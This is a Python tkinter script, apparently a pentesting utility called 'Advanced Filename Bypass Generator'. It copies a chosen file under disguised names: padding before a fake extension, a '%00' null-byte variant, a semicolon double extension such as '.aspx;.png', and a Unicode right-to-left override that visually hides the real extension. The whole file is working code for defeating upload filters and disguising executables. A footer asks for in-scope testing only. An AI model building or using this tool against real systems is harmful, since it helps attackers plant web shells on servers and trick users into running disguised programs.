import tkinter as tk
from tkinter import filedialog, messagebox
import os, random, string

# ----------------------------- Helpers -----------------------------
INVALID_CHARS = '<>:\"/\\|?*'
RTL_CHAR = "\u202E"  # Right-to-Left Override

def sanitize_filename(name: str) -> str:
    return ''.join('_' if c in INVALID_CHARS else c for c in name)

# ----------------------------- Core logic -----------------------------

def build_padded_name(name_part, real_ext, pad_chars, fake_ext):
    return f"{name_part}{pad_chars}{real_ext}{fake_ext}"

def build_null_name(name_part, real_ext, fake_ext):
    return f"{name_part}{real_ext}%00{fake_ext}"

def build_double_name(name_part, real_ext, fake_ext):
    return f"{name_part}{real_ext};{fake_ext}"

def build_unicode_name(name_part, real_ext, pad_chars, fake_ext):
    # Use RTL override to visually hide the fake extension in some viewers
    # We insert RTL before the reversed fake extension
    rev_fake = fake_ext[::-1]
    return f"{name_part}{pad_chars}{real_ext}{RTL_CHAR}{rev_fake}"

# ----------------------------- GUI actions -----------------------------

def select_file():
    path = filedialog.askopenfilename(title="Select a file to modify")
    if path:
        entry_file.delete(0, tk.END)
        entry_file.insert(0, path)
        # default output dir to the file's folder
        entry_outdir.delete(0, tk.END)
        entry_outdir.insert(0, os.path.dirname(path))

def select_output_dir():
    d = filedialog.askdirectory(title="Select output directory")
    if d:
        entry_outdir.delete(0, tk.END)
        entry_outdir.insert(0, d)

def generate_file():
    file_path = entry_file.get().strip()
    out_dir = entry_outdir.get().strip() or os.path.dirname(file_path)
    extra_chars = entry_chars.get().strip()
    fake_ext = entry_ext.get().strip()
    use_null = var_null.get()
    use_unicode = var_unicode.get()
    use_double = var_double.get()
    use_random = var_random.get()

    if not file_path or not os.path.isfile(file_path):
        messagebox.showerror("Error", "Please select a valid file to modify.")
        return

    if not extra_chars.isdigit():
        messagebox.showerror("Error", "Extra characters must be a number.")
        return

    extra_chars = int(extra_chars)
    if extra_chars < 0 or extra_chars > 200:
        messagebox.showerror("Error", "Extra characters must be between 0 and 200.")
        return

    if not fake_ext.startswith('.'):
        fake_ext = '.' + fake_ext

    # read original content once
    try:
        with open(file_path, 'rb') as f:
            content = f.read()
    except Exception as e:
        messagebox.showerror("Error", f"Failed to read source file:\n{e}")
        return

    base_name = os.path.basename(file_path)
    name_part, real_ext = os.path.splitext(base_name)

    # create padding
    if use_random:
        pad_chars = ''.join(random.choice(string.ascii_letters) for _ in range(extra_chars))
    else:
        pad_chars = 'A' * extra_chars

    created = []

    # Basic padded filename
    basic_name = build_padded_name(name_part, real_ext, pad_chars, fake_ext)
    safe_basic = sanitize_filename(basic_name)[:240]
    path_basic = os.path.join(out_dir, safe_basic)
    try:
        with open(path_basic, 'wb') as out:
            out.write(content)
        created.append(path_basic)
    except Exception as e:
        messagebox.showerror("Error", f"Failed to write file {path_basic}:\n{e}")
        return

    # Null byte variant
    if use_null:
        null_name = build_null_name(name_part, real_ext, fake_ext)
        safe_null = sanitize_filename(null_name)[:240]
        path_null = os.path.join(out_dir, safe_null)
        try:
            with open(path_null, 'wb') as out:
                out.write(content)
            created.append(path_null)
        except Exception as e:
            messagebox.showwarning("Warning", f"Failed to write null byte variant: {e}")

    # Double extension
    if use_double:
        double_name = build_double_name(name_part, real_ext, fake_ext)
        safe_double = sanitize_filename(double_name)[:240]
        path_double = os.path.join(out_dir, safe_double)
        try:
            with open(path_double, 'wb') as out:
                out.write(content)
            created.append(path_double)
        except Exception as e:
            messagebox.showwarning("Warning", f"Failed to write double-extension variant: {e}")

    # Unicode RTL variant
    if use_unicode:
        uni_name = build_unicode_name(name_part, real_ext, pad_chars, fake_ext)
        safe_uni = sanitize_filename(uni_name)[:240]
        path_uni = os.path.join(out_dir, safe_uni)
        try:
            with open(path_uni, 'wb') as out:
                out.write(content)
            created.append(path_uni)
        except Exception as e:
            messagebox.showwarning("Warning", f"Failed to write unicode variant: {e}")

    # Show results
    if created:
        msg = "Created files:\n" + "\n".join(created)
        messagebox.showinfo("Success", msg)
    else:
        messagebox.showinfo("Result", "No files were created.")

# ----------------------------- UI -----------------------------
root = tk.Tk()
root.title("Advanced Filename Bypass Generator")
root.geometry("640x360")

# File input
tk.Label(root, text="Select File:").grid(row=0, column=0, sticky="w", padx=10, pady=8)
entry_file = tk.Entry(root, width=60)
entry_file.grid(row=0, column=1, padx=5)
btn_browse = tk.Button(root, text="Browse...", command=select_file)
btn_browse.grid(row=0, column=2, padx=5)

# Output dir
tk.Label(root, text="Output Directory:").grid(row=1, column=0, sticky="w", padx=10, pady=8)
entry_outdir = tk.Entry(root, width=60)
entry_outdir.grid(row=1, column=1, padx=5)
btn_out = tk.Button(root, text="Browse...", command=select_output_dir)
btn_out.grid(row=1, column=2, padx=5)

# Extra chars and fake ext
tk.Label(root, text="Extra Characters:").grid(row=2, column=0, sticky="w", padx=10, pady=8)
entry_chars = tk.Entry(root, width=10)
entry_chars.grid(row=2, column=1, sticky='w')
entry_chars.insert(0, "10")

tk.Label(root, text="Fake Extension:").grid(row=3, column=0, sticky="w", padx=10)
entry_ext = tk.Entry(root, width=15)
entry_ext.grid(row=3, column=1, sticky='w')
entry_ext.insert(0, ".png")

# Advanced options
var_null = tk.BooleanVar()
var_unicode = tk.BooleanVar()
var_double = tk.BooleanVar()
var_random = tk.BooleanVar()

tk.Checkbutton(root, text="Null Byte Injection (%00)", variable=var_null).grid(row=4, column=1, sticky='w', padx=10)
tk.Checkbutton(root, text="Unicode RTL Override", variable=var_unicode).grid(row=5, column=1, sticky='w', padx=10)
tk.Checkbutton(root, text="Double Extension (e.g. .aspx;.png)", variable=var_double).grid(row=6, column=1, sticky='w', padx=10)
tk.Checkbutton(root, text="Random Padding Characters", variable=var_random).grid(row=7, column=1, sticky='w', padx=10)

# Action buttons
btn_gen = tk.Button(root, text="Generate Modified File(s)", command=generate_file, bg='green', fg='white')
btn_gen.grid(row=8, column=1, pady=18)

# Footer note
tk.Label(root, text="Tip: Generated files are saved to the output directory. Use safe, in-scope testing only.").grid(row=9, column=0, columnspan=3, pady=6)

root.mainloop()
